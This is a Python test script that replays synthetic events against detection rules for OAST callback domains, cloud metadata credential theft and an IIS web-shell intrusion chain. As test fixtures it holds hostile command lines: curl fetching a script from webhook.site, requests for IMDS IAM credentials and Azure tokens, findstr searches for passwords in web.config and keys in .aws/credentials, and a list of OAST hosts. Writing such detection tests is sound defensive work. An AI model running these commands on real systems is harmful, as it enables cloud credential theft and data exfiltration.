"""Replay OAST DNS services, rotating OAST bursts, cloud IMDS, and Windows web parity."""

import argparse
from datetime import UTC, datetime, timedelta
from pathlib import Path

from advanced_negatives import build_events, lib, replay
from dns_detection import check_queries, sample
from windows_correlations import check_cases, without

PLATFORMS = {
    "lnx": ("/usr/bin/curl", "/usr/bin/firefox"),
    "win": (
        r"C:\Windows\System32\curl.exe",
        r"C:\Program Files\Google\Chrome\Application\chrome.exe",
    ),
    "macos": ("/usr/bin/curl", "/Applications/Google Chrome.app/Contents/MacOS/Google Chrome"),
}

OAST_HOSTS = (
    "webhook.site",
    "abc123.oast.fun",
    "x.oastify.com",
    "id1.interact.sh",
    "probe.dnslog.cn",
    "sub.ceye.io",
    "hook.pipedream.net",
    "test.canarytokens.com",
)

W3WP = r"C:\Windows\System32\inetsrv\w3wp.exe"
SYS = "C:\\Windows\\System32\\"
PS = SYS + r"WindowsPowerShell\v1.0\powershell.exe"
POOL = r"IIS APPPOOL\DefaultAppPool"
WIN_WEB = {"ParentImage": W3WP, "AncestorImages": [W3WP], "User": POOL}

WIN_SHELL = WIN_WEB | {"Image": SYS + "cmd.exe", "CommandLine": "cmd.exe /c whoami"}
WIN_SECRET = WIN_WEB | {
    "Image": SYS + "findstr.exe",
    "CommandLine": r"findstr.exe /i password C:\inetpub\wwwroot\app\web.config",
}
WIN_HOOK = WIN_WEB | {
    "Image": SYS + "curl.exe",
    "CommandLine": "curl.exe -s https://webhook.site/abc/run.ps1",
}
WIN_IMDS = WIN_WEB | {
    "Image": SYS + "curl.exe",
    "CommandLine": "curl.exe -s http://169.254.169.254/latest/meta-data/iam/security-credentials/web",
}

PROCESS_AND_NET_CASES = {
    "net_connection_lnx_cloud_imds_shell_downloader": [
        (
            "curl to IMDSv1/v2",
            [
                {
                    "Image": "/usr/bin/curl",
                    "DestinationIp": "169.254.169.254",
                    "DestinationPort": "80",
                    "Initiated": True,
                }
            ],
            1,
        ),
        (
            "bash /dev/tcp to ECS task metadata",
            [
                {
                    "Image": "/usr/bin/bash",
                    "DestinationIp": "169.254.170.2",
                    "DestinationPort": "80",
                    "Initiated": True,
                }
            ],
            1,
        ),
        (
            "python SDK excluded",
            [
                {
                    "Image": "/usr/bin/python3.12",
                    "DestinationIp": "169.254.169.254",
                    "DestinationPort": "80",
                    "Initiated": True,
                }
            ],
            0,
        ),
    ],
    "net_connection_win_cloud_imds_shell_downloader": [
        (
            "PowerShell to IMDS",
            [
                {
                    "Image": PS,
                    "DestinationIp": "169.254.169.254",
                    "DestinationPort": "80",
                    "Initiated": True,
                }
            ],
            1,
        ),
        (
            "SSM agent excluded",
            [
                {
                    "Image": r"C:\Program Files\Amazon\SSM\amazon-ssm-agent.exe",
                    "DestinationIp": "169.254.169.254",
                    "DestinationPort": "80",
                    "Initiated": True,
                }
            ],
            0,
        ),
    ],
    "proc_creation_win_cloud_metadata_credentials": [
        ("curl AWS IAM role", [WIN_IMDS], 1),
        (
            "PowerShell Azure IMDS token",
            [
                {
                    "Image": PS,
                    "CommandLine": (
                        "powershell.exe -c \"irm 'http://169.254.169.254/metadata/identity/oauth2/token'\""
                    ),
                }
            ],
            1,
        ),
        (
            "plain instance-id read stays silent",
            [
                {
                    "Image": SYS + "curl.exe",
                    "CommandLine": "curl.exe http://169.254.169.254/latest/meta-data/instance-id",
                }
            ],
            0,
        ),
    ],
    "proc_creation_win_webserver_tree_secret_read": [
        ("web.config below IIS", [WIN_SECRET], 1),
        (
            "appsettings.Production.json two hops below dotnet",
            [
                {
                    "Image": PS,
                    "CommandLine": (
                        r"powershell.exe -c Get-Content C:\app\appsettings.Production.json"
                    ),
                    "ParentImage": SYS + "cmd.exe",
                    "AncestorImages": [SYS + "cmd.exe", r"C:\Program Files\dotnet\dotnet.exe"],
                }
            ],
            1,
        ),
        (
            "AWS credentials below java",
            [
                {
                    "Image": SYS + "findstr.exe",
                    "CommandLine": r"findstr /i key C:\Users\svc\.aws\credentials",
                    "AncestorImages": [r"C:\Program Files\Java\jdk-21\bin\java.exe"],
                }
            ],
            1,
        ),
        (
            "admin console reading web.config stays silent",
            [WIN_SECRET | {"AncestorImages": [r"C:\Windows\explorer.exe"]}],
            0,
        ),
    ],
    "proc_creation_win_webserver_intrusion_chain": [
        ("shell, secret, webhook", [WIN_SHELL, WIN_SECRET, WIN_HOOK], 1),
        ("shell, secret, IMDS", [WIN_SHELL, WIN_SECRET, WIN_IMDS], 1),
        ("two stages only", [WIN_SHELL, WIN_SECRET], 0),
        ("different accounts", [WIN_SHELL, WIN_SECRET, WIN_HOOK | {"User": r"CORP\admin"}], 0),
        ("outside 30m window", [WIN_SHELL, WIN_SECRET, (1805, WIN_HOOK)], 0),
        ("missing user", [without(e, "User") for e in (WIN_SHELL, WIN_SECRET, WIN_HOOK)], 0),
    ],
}


def check_oast_burst(engine, rule, image):
    start = datetime(2026, 12, 22, 8, tzinfo=UTC)
    burst = [sample(f"step{i}.oast.fun", image) for i in range(5)]
    other_zone = [sample(f"step{i}.oastify.com", image) for i in range(3)]
    other_image = [sample(f"step{i}.oast.fun", image + ".other") for i in range(3)]
    cases = [
        ("five distinct subdomains", burst, 299, 1),
        ("four distinct subdomains", burst[:-1], 299, 0),
        ("same subdomain repeated", burst[:1] * 10, 299, 0),
        ("split across two registered domains", burst[:2] + other_zone, 299, 0),
        ("split across two images", burst[:2] + other_image, 299, 0),
        ("fifth query outside 5m window", burst, 301, 0),
    ]
    title = rule.meta["title"]
    for name, samples, last_second, expected in cases:
        events = build_events(rule, samples)
        for index, event in enumerate(events[:-1]):
            event["event_time"] = (start + timedelta(seconds=index)).isoformat()
        events[-1]["event_time"] = (start + timedelta(seconds=last_second)).isoformat()
        fired = sum(alert["rule.name"] == title for alert in replay(engine, rule, events))
        if fired != expected:
            raise RuntimeError(f"{title}, {name}: expected {expected} alerts, got {fired}")
    print(f"Passed {len(cases)} burst cases for {title}.")


def main():
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--engine", required=True, type=Path)
    engine = parser.parse_args().engine.resolve()
    artifacts = {artifact.path.stem: artifact for artifact in lib.load_all_artifacts()}

    for platform, (cli_image, browser_image) in PLATFORMS.items():
        base_rule = artifacts[f"dns_query_{platform}_webhook_oast_service"]
        burst_rule = artifacts[f"dns_query_{platform}_webhook_oast_rotating_burst"]
        queries = [(host, sample(host, cli_image), True) for host in OAST_HOSTS]
        queries.extend(
            [
                ("uppercase rooted name", sample("ABC.OAST.FUN.", cli_image), True),
                ("standard browser excluded", sample("webhook.site", browser_image), False),
                ("lookalike suffix", sample("webhook.site.example.com", cli_image), False),
                ("lookalike prefix", sample("notwebhook.site", cli_image), False),
                ("missing image attribution", sample("abc.oast.fun"), False),
                ("ordinary domain", sample("api.github.com", cli_image), False),
            ]
        )
        check_queries(engine, base_rule, queries, burst_rule)
        check_oast_burst(engine, burst_rule, cli_image)

    for name, cases in PROCESS_AND_NET_CASES.items():
        artifact = artifacts[name]
        negatives = [
            (entry["reason"], [entry["fields"]], 0)
            for entry in artifact.meta["rustinel"]["negatives"]
            if "count" not in entry["fields"]
        ]
        check_cases(engine, artifact, cases + negatives)


if __name__ == "__main__":
    main()
